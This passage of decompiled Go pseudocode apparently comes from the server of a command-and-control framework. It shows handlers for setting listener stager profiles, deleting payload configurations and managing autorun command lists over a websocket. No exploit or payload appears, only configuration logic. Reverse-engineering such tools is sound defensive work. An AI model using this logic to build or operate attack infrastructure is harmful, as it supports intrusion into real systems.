  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v55;
    *v10 = (void *)v55;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v55;
  }
  v8[1] = v9;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v59, "listener_name", 13)._1 != 0 )
  {
    v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v59, "listener_name", 13);
    if ( (RTYPE *)*v13 != &RTYPE_string )
      runtime.panicdottypeE(*v13, &RTYPE_string, &`RTYPE_interface {}`);
    v14 = (__int64 *)v13[1];
    v12 = *v14;
    v11 = v14[1];
  }
  else
  {
    v11 = 0;
    v12 = 0;
  }
  if ( v11 == 0 )
    return main.write_websocket(v60, v50);
  v46 = v11;
  v52 = v12;
  v56 = runtime.convTstring(v12, v11);
  v15 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "listener_name", 13);
  *v15 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v17 = runtime.gcWriteBarrier2();
    v16 = v56;
    *v17 = (void *)v56;
    v17[1] = (void *)v15[1];
  }
  else
  {
    v16 = v56;
  }
  v15[1] = v16;
  v67 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v59, "stage_count", 11);
  if ( v67._1 != 0 )
  {
    if ( *(RTYPE **)v67._0 != &RTYPE_float64 )
      runtime.panicdottypeE(*(_QWORD *)v67._0, &RTYPE_float64, &`RTYPE_interface {}`);
    v18 = (__int64)**(double **)(v67._0 + 8LL);
  }
  else
  {
    v18 = 0;
  }
  v47 = v18;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v59, "profile", 7)._1 != 0 )
  {
    v21 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v59, "profile", 7);
    if ( (RTYPE *)*v21 != &RTYPE_string )
      runtime.panicdottypeE(*v21, &RTYPE_string, &`RTYPE_interface {}`);
    v22 = (__int64 *)v21[1];
    v20 = *v22;
    v19 = v22[1];
  }
  else
  {
    v19 = 0;
    v20 = 0;
  }
  v45 = v19;
  v51 = v20;
  v68 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v59, "remove", 6);
  if ( v68._1 != 0 )
  {
    if ( *(RTYPE **)v68._0 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v68._0, &RTYPE_bool, &`RTYPE_interface {}`);
    v53 = *(_BYTE **)(v68._0 + 8LL);
    v49 = (unsigned __int8)*v53;
    v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "remove", 6);
    *v23 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v24 = (void *)v23[1];
      *runtime.gcWriteBarrier1() = v24;
    }
    v23[1] = (char *)&unk_B2D6C0 + 8 * v49;
    if ( *v53 != 0 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v69 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v52, v46);
      if ( v69._1 != 0 )
      {
        if ( *(RTYPE **)v69._0 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v69._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v69._0 + 8LL), "stager", 6);
      }
      v25 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v25 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v25);
      v26 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "status", 6);
      *v26 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v27 = (void *)v26[1];
        *runtime.gcWriteBarrier1() = v27;
      }
      v26[1] = &unk_B2D6C8;
      return main.write_websocket(v60, v50);
    }
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v70 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v52, v46);
  if ( v70._1 != 0 )
  {
    v54 = runtime.makemap_small(v70._0);
    v57 = runtime.convTstring(v51, v45);
    v29 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "profile", 7);
    *v29 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v31 = runtime.gcWriteBarrier2();
      v30 = v57;
      *v31 = (void *)v57;
      v31[1] = (void *)v29[1];
    }
    else
    {
      v30 = v57;
    }
    v29[1] = v30;
    v58 = runtime.convT64(v47);
    v32 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "stage_count", 11);
    *v32 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v34 = runtime.gcWriteBarrier2();
      v33 = v58;
      *v34 = (void *)v58;
      v34[1] = (void *)v32[1];
    }
    else
    {
      v33 = v58;
    }
    v32[1] = v33;
    v35 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v52, v46);
    if ( (RTYPE *)*v35 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*v35, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v36 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v35[1], "stager", 6);
    *v36 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v38 = runtime.gcWriteBarrier2();
      v37 = v54;
      *v38 = (void *)v54;
      v38[1] = (void *)v36[1];
    }
    else
    {
      v37 = v54;
    }
    v36[1] = v37;
    v39 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v39 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v39);
    v61 = 0;
    v62 = 0;
    v40 = runtime.convTstring(v52, v46);
    *(_QWORD *)&v61 = &RTYPE_string;
    *((_QWORD *)&v61 + 1) = v40;
    v41 = runtime.convTstring(v51, v45);
    *(_QWORD *)&v62 = &RTYPE_string;
    *((_QWORD *)&v62 + 1) = v41;
    v71 = fmt.Sprintf("Profile stage enabled [%s => %s]", 32, &v61, 2, 2);
    `p_struct { F uintptr; .autotmp_37 string }` = (`struct { F uintptr; .autotmp_37 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_37 string }`);
    `p_struct { F uintptr; .autotmp_37 string }`->.F = (uintptr)main.br_set_stage.func1;
    `p_struct { F uintptr; .autotmp_37 string }`->.autotmp_37.len = v71._1;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = (void *)v71._0;
    `p_struct { F uintptr; .autotmp_37 string }`->.autotmp_37.str = (uint8 *)v71._0;
    runtime.newproc(`p_struct { F uintptr; .autotmp_37 string }`);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v42 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "status", 6);
    *v42 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v43 = (void *)v42[1];
      *runtime.gcWriteBarrier1() = v43;
    }
    v42[1] = &unk_B2D6C8;
  }
  v44 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v44 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v44);
  return main.write_websocket(v60, v50);
}


/* ---- main.br_set_stage.func1  @ ./brute_listener_api.go:3692  ---- */


/* ---- main.br_delete_payload_config  @ ./brute_listener_api.go:3701  ---- */
// main.br_delete_payload_config
__int64 __golang main.br_delete_payload_config(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 *v11; // rdx
  __int64 v12; // rcx
  __int64 v13; // rdi
  _QWORD *v14; // rax
  void *v15; // rcx
  _QWORD *v17; // rax
  void *v18; // rcx
  void **v19; // r11
  _QWORD *v20; // rax
  __int64 v21; // rcx
  void **v22; // r11
  _QWORD *v23; // rax
  __int64 v24; // rcx
  void **v25; // r11
  __int64 v26; // rbx
  __int64 v27; // [rsp+30h] [rbp-B8h]
  __int64 v28; // [rsp+38h] [rbp-B0h]
  __int64 v29; // [rsp+40h] [rbp-A8h]
  __int64 v30; // [rsp+48h] [rbp-A0h]
  void *v31; // [rsp+50h] [rbp-98h]
  __int64 v32; // [rsp+58h] [rbp-90h]
  __int64 v33; // [rsp+60h] [rbp-88h]
  __int64 v34; // [rsp+68h] [rbp-80h]
  __int64 v35; // [rsp+68h] [rbp-80h]
  __int64 v36; // [rsp+70h] [rbp-78h]
  __int64 v37; // [rsp+78h] [rbp-70h]
  _QWORD v38[13]; // [rsp+80h] [rbp-68h] BYREF
  __int64 v39; // [rsp+F0h] [rbp+8h]
  __int64 v40; // [rsp+F8h] [rbp+10h]
  __int64 v41; // [rsp+100h] [rbp+18h]
  __QWORD__BYTE v42; // 0:kr00_16.16

  while ( (unsigned __int64)&v38[2] <= *(_QWORD *)(v3 + 16) )
  {
    v39 = a1;
    v40 = a2;
    v41 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v39;
    a2 = v40;
    a3 = v41;
  }
  v37 = a2;
  v36 = a3;
  v29 = a1;
  v30 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v34 = runtime.convT64(v29);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v34;
    *v10 = (void *)v34;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v34;
  }
  v8[1] = v9;
  v42 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v36, "payload_config", 14);
  if ( v42._1 != 0 )
  {
    if ( *(RTYPE **)v42._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v42._0, &RTYPE_string, &`RTYPE_interface {}`);
    v11 = *(__int64 **)(v42._0 + 8LL);
    v12 = *v11;
    v33 = *v11;
    v13 = v11[1];
    v28 = v13;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v12 = v33;
      v13 = v28;
    }
    runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v12, v13);
    v14 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "status", 6);
    *v14 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v15 = (void *)v14[1];
      *runtime.gcWriteBarrier1() = v15;
    }
    v14[1] = &unk_B2D6C8;
    v32 = runtime.makemap_small(v14);
    memset(v38, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v38);
    while ( v38[0] != 0 )
    {
      v27 = *(_QWORD *)v38[1];
      v31 = *(void **)(v38[1] + 8LL);
      v17 = (_QWORD *)runtime.mapassign_faststr(
                        &`RTYPE_map[string]interface {}`,
                        v32,
                        *(_QWORD *)v38[0],
                        *(_QWORD *)(v38[0] + 8LL));
      *v17 = v27;
      if ( dword_B89DB0 != 0 )
      {
        v19 = runtime.gcWriteBarrier2();
        v18 = v31;
        *v19 = v31;
        v19[1] = (void *)v17[1];
      }
      else
      {
        v18 = v31;
      }
      v17[1] = v18;
      runtime.mapiternext(v38);
    }
    v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "payload_config", 14);
    *v20 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v22 = runtime.gcWriteBarrier2();
      v21 = v32;
      *v22 = (void *)v32;
      v22[1] = (void *)v20[1];
    }
    else
    {
      v21 = v32;
    }
    v20[1] = v21;
    v35 = runtime.convTstring(v33, v28);
    v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v30, "deleted_config", 14);
    *v23 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v25 = runtime.gcWriteBarrier2();
      v24 = v35;
      *v25 = (void *)v35;
      v25[1] = (void *)v23[1];
    }
    else
    {
      v24 = v35;
    }
    v23[1] = v24;
    v26 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v26 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v26);
  }
  return main.write_websocket(v37, v30);
}


/* ---- main.br_set_autoruns  @ ./brute_listener_api.go:3721  ---- */
// main.br_set_autoruns
__int64 __golang main.br_set_autoruns(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  RTYPE *v11; // rdx
  void **v12; // rsi
  __int64 v13; // rdx
  __int64 v14; // rax
  void *v15; // r10
  void *v16; // r11
  __int64 v17; // rbx
  __int64 v18; // rcx
  void **v19; // r11
  __int64 v20; // rdx
  void **v21; // r11
  _QWORD *v22; // rax
  void *v23; // rsi
  _QWORD *v24; // rax
  __int64 v25; // rsi
  void **v26; // r11
  __int64 v27; // rbx
  __int64 *v28; // rax
  unsigned int v29; // eax
  __int64 v30; // rbx
  unsigned int v31; // ecx
  __int64 v32; // r8
  __int64 v33; // r9
  __int64 v34; // r10
  __int64 v35; // rax
  __int64 v36; // rcx
  __int64 v37; // rdx
  void **v38; // r11
  _QWORD *v39; // rax
  void *v40; // rdx
  _QWORD *v41; // rax
  __int64 v42; // rcx
  void **v43; // r11
  __int64 v44; // rbx
  __int64 v45; // rax
  uint8 *v46; // rcx
  void **v47; // r11
  __int64 v49; // [rsp+0h] [rbp-78h]
  RTYPE *v50; // [rsp+8h] [rbp-70h]
  __int64 v51; // [rsp+10h] [rbp-68h]
  __int64 v52; // [rsp+18h] [rbp-60h]
  void *v53; // [rsp+18h] [rbp-60h]
  __int64 v54; // [rsp+18h] [rbp-60h]
  __int64 v55; // [rsp+18h] [rbp-60h]
  __int64 v56; // [rsp+20h] [rbp-58h]
  unsigned int v57; // [rsp+28h] [rbp-50h]
  void **v58; // [rsp+30h] [rbp-48h]
  void *v59; // [rsp+38h] [rbp-40h]
  uint8 *v60; // [rsp+40h] [rbp-38h] BYREF
  __int64 v61; // [rsp+48h] [rbp-30h]
  __int64 v62; // [rsp+50h] [rbp-28h]
  __int64 v63; // [rsp+58h] [rbp-20h]
  __int128 v64; // [rsp+60h] [rbp-18h] BYREF
  __int64 v65; // [rsp+80h] [rbp+8h]
  __int64 v66; // [rsp+88h] [rbp+10h]
  __int64 v67; // [rsp+90h] [rbp+18h]
  `struct { F uintptr; .autotmp_18 string }` *`p_struct { F uintptr; .autotmp_18 string }`; // 0:rax.8
  __QWORD__BYTE v69; // 0:kr00_16.16
  _2__QWORDs v70; // 0:kr20_16.16

  while ( (unsigned __int64)&v60 <= *(_QWORD *)(v3 + 16) )
  {
    v65 = a1;
    v66 = a2;
    v67 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v65;
    a2 = v66;
    a3 = v67;
  }
  v63 = a2;
  v52 = a1;
  v62 = a3;
  v56 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v61 = runtime.convT64(v52);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v61;
    *v10 = (void *)v61;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v61;
  }
  v8[1] = v9;
  v69 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v62, "autorun-shared", 7);
  v11 = *(RTYPE **)v69._0;
  v12 = *(void ***)(v69._0 + 8LL);
  if ( v69._1 != 0 )
  {
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      v58 = v12;
      v50 = v11;
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v11 = v50;
      v12 = v58;
    }
    if ( v11 != &RTYPE_string )
      runtime.panicdottypeE(v11, &RTYPE_string, &`RTYPE_interface {}`);
    v13 = qword_B59A78 + 1;
    v14 = qword_B59A70;
    v15 = *v12;
    v16 = v12[1];
    if ( qword_B59A80 < (unsigned __int64)(qword_B59A78 + 1) )
    {
      v53 = v12[1];
      v60 = (uint8 *)*v12;
      v14 = runtime.growslice(1, &RTYPE_string);
      qword_B59A80 = v18;
      if ( dword_B89DB0 != 0 )
      {
        v19 = runtime.gcWriteBarrier2();
        *v19 = (void *)v14;
        v19[1] = (void *)qword_B59A70;
      }
      qword_B59A70 = v14;
      v15 = v60;
      v16 = v53;
      v13 = v17;
    }
    qword_B59A78 = v13;
    v20 = 16 * (v13 - 1);
    *(_QWORD *)(v14 + v20 + 8) = v16;
    if ( dword_B89DB0 != 0 )
    {
      v21 = runtime.gcWriteBarrier2();
      *v21 = v15;
      v21[1] = *(void **)(v14 + v20);
    }
    *(_QWORD *)(v14 + v20) = v15;
    v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "status", 6);
    *v22 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v23 = (void *)v22[1];
      *runtime.gcWriteBarrier1() = v23;
    }
    v22[1] = &unk_B2D6C8;
    v61 = runtime.convTslice(qword_B59A70, qword_B59A78, qword_B59A80);
    v24 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "autoruns", 8);
    *v24 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v26 = runtime.gcWriteBarrier2();
      v25 = v61;
      *v26 = (void *)v61;
      v26[1] = (void *)v24[1];
    }
    else
    {
      v25 = v61;
    }
    v24[1] = v25;
    v27 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v27 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v27);
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v62, "autoruns", 8)._1 != 0 )
  {
    v28 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v62, "autoruns", 8);
    v29 = (unsigned int)main.interface2slice(*v28, v28[1]);
    v49 = v30;
    v57 = v29;
    v31 = v29;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v31 = v57;
      v30 = v49;
    }
    v32 = qword_B59A78;
    v33 = qword_B59A78 + v30;
    v34 = qword_B59A80;
    v35 = qword_B59A70;
    if ( qword_B59A80 < (unsigned __int64)(qword_B59A78 + v30) )
    {
      v54 = qword_B59A78;
      v35 = runtime.growslice(v30, &RTYPE_string);
      v32 = v54;
      v34 = v36;
      v33 = v30;
      v31 = v57;
      LODWORD(v30) = v49;
    }
    v55 = v34;
    v51 = v33;
    v59 = (void *)v35;
    runtime.typedslicecopy(
      (unsigned int)&RTYPE_string,
      v35 + (((v32 - v34) >> 63) & (16 * v32)),
      v33 - v32,
      v31,
      v30,
      v35 + (((v32 - v34) >> 63) & (16 * v32)),
      v33 - v32,
      v34,
      ((v32 - v34) >> 63) & (16 * v32));
    qword_B59A78 = v51;
    qword_B59A80 = v55;
    if ( dword_B89DB0 != 0 )
    {
      v38 = runtime.gcWriteBarrier2();
      v37 = (__int64)v59;
      *v38 = v59;
      v38[1] = (void *)qword_B59A70;
    }
    else
    {
      v37 = (__int64)v59;
    }
    qword_B59A70 = v37;
    v39 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "status", 6);
    *v39 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v40 = (void *)v39[1];
      *runtime.gcWriteBarrier1() = v40;
    }
    v39[1] = &unk_B2D6C8;
    v61 = runtime.convTslice(qword_B59A70, qword_B59A78, qword_B59A80);
    v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v56, "autoruns", 8);
    *v41 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v43 = runtime.gcWriteBarrier2();
      v42 = v61;
      *v43 = (void *)v61;
      v43[1] = (void *)v41[1];
    }
    else
    {
      v42 = v61;
    }
    v41[1] = v42;
    v44 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v44 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v44);
    v64 = 0;
    v45 = runtime.convT64(v49);
    *(_QWORD *)&v64 = &RTYPE_int;
    *((_QWORD *)&v64 + 1) = v45;
    v70 = fmt.Sprintf("%d Autorun(s) added", 19, &v64, 1, 1);
    v60 = (uint8 *)v70._0;
    `p_struct { F uintptr; .autotmp_18 string }` = (`struct { F uintptr; .autotmp_18 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_18 string }`);
    `p_struct { F uintptr; .autotmp_18 string }`->.F = (uintptr)main.br_set_autoruns.func1;
    `p_struct { F uintptr; .autotmp_18 string }`->.autotmp_18.len = v70._1;
    if ( dword_B89DB0 != 0 )
    {
      v47 = runtime.gcWriteBarrier1();
      v46 = v60;
      *v47 = v60;
    }
    else
    {
      v46 = v60;
    }
    `p_struct { F uintptr; .autotmp_18 string }`->.autotmp_18.str = v46;
    runtime.newproc(`p_struct { F uintptr; .autotmp_18 string }`);
  }
  return main.write_websocket(v63, v56);
}


/* ---- main.br_set_autoruns.func1  @ ./brute_listener_api.go:3741  ---- */


/* ---- main.br_fetch_autoruns  @ ./brute_listener_api.go:3746  ---- */
// main.br_fetch_autoruns
__int64 __golang main.br_fetch_autoruns(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  _QWORD *v11; // rax
  __int64 v12; // rcx
  void **v13; // r11
  __int64 v14; // rbx
  __int64 v16; // [rsp+0h] [rbp-28h]
  __int64 v17; // [rsp+8h] [rbp-20h]
  __int64 v18; // [rsp+10h] [rbp-18h]
  __int64 v19; // [rsp+10h] [rbp-18h]
  __int64 v20; // [rsp+18h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF
  __int64 v22; // [rsp+30h] [rbp+8h]
  __int64 v23; // [rsp+38h] [rbp+10h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v22 = a1;
    v23 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v22;
    a2 = v23;
  }
  v20 = a2;
  v16 = a1;
  v3 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v3 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v17 = runtime.makemap_small(v3);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v18 = runtime.convT64(v16);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v18;
    *v10 = (void *)v18;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v18;
  }
  v8[1] = v9;
  v19 = runtime.convTslice(qword_B59A70, qword_B59A78, qword_B59A80);
  v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "autoruns", 8);
  *v11 = &`RTYPE_[]string`;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    v12 = v19;
    *v13 = (void *)v19;
    v13[1] = (void *)v11[1];
  }
  else
  {
    v12 = v19;
  }
  v11[1] = v12;
  v14 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v14 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
  return main.write_websocket(v20, v17);
}


/* ---- main.br_delete_autoruns  @ ./brute_listener_api.go:3758  ---- */
// main.br_delete_autoruns
__int64 __golang main.br_delete_autoruns(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  RTYPE *v11; // rdx
  _QWORD *v12; // rsi
  __int64 v13; // r9
  unsigned __int64 i; // rax
  unsigned __int64 v16; // r11
  __int64 v17; // rax
  __int64 v18; // rcx
  __int64 v19; // rax
  __int64 v20; // rax
  __int64 v21; // rbx
  int v22; // ecx
  __int64 v23; // rbx
  unsigned __int64 v24; // rax
  __int64 v25; // r8
  __int64 v26; // r9
  unsigned __int64 v27; // rdi
  __int64 v28; // r10
  __int64 v29; // rax
  int v30; // edx
  __int64 v31; // rsi
  __int64 v32; // rax
  __int64 v33; // rcx
  __int64 v34; // rbx
  __int64 v35; // rax
  void **v36; // r11
  _QWORD *v37; // rax
  __int64 v38; // rdx
  void **v39; // r11
  __int64 v40; // rbx
  _QWORD *v41; // rax
  void *v42; // rcx
  RTYPE *v43; // [rsp+0h] [rbp-58h]
  int v44; // [rsp+8h] [rbp-50h]
  unsigned __int64 v45; // [rsp+10h] [rbp-48h]
  unsigned __int64 v46; // [rsp+10h] [rbp-48h]
  __int64 v47; // [rsp+10h] [rbp-48h]
  __int64 v48; // [rsp+18h] [rbp-40h]
  __int64 v49; // [rsp+18h] [rbp-40h]
  __int64 v50; // [rsp+18h] [rbp-40h]
  __int64 v51; // [rsp+18h] [rbp-40h]
  __int64 v52; // [rsp+20h] [rbp-38h]
  _QWORD *v53; // [rsp+28h] [rbp-30h]
  int v54; // [rsp+30h] [rbp-28h]
  void *v55; // [rsp+30h] [rbp-28h]
  __int64 v56; // [rsp+38h] [rbp-20h]
  __int64 v57; // [rsp+38h] [rbp-20h]
  __int64 v58; // [rsp+40h] [rbp-18h]
  __int64 v59; // [rsp+48h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+58h] [rbp+0h] BYREF
  __int64 v61; // [rsp+60h] [rbp+8h]
  __int64 v62; // [rsp+68h] [rbp+10h]
  __int64 v63; // [rsp+70h] [rbp+18h]
  __QWORD__BYTE v64; // 0:kr00_16.16

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v3 + 16) )
  {
    v61 = a1;
    v62 = a2;
    v63 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v61;
    a2 = v62;
    a3 = v63;
  }
  v59 = a3;
  v58 = a2;
  v48 = a1;
  v52 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "status", 6);
  *v6 = &RTYPE_bool;
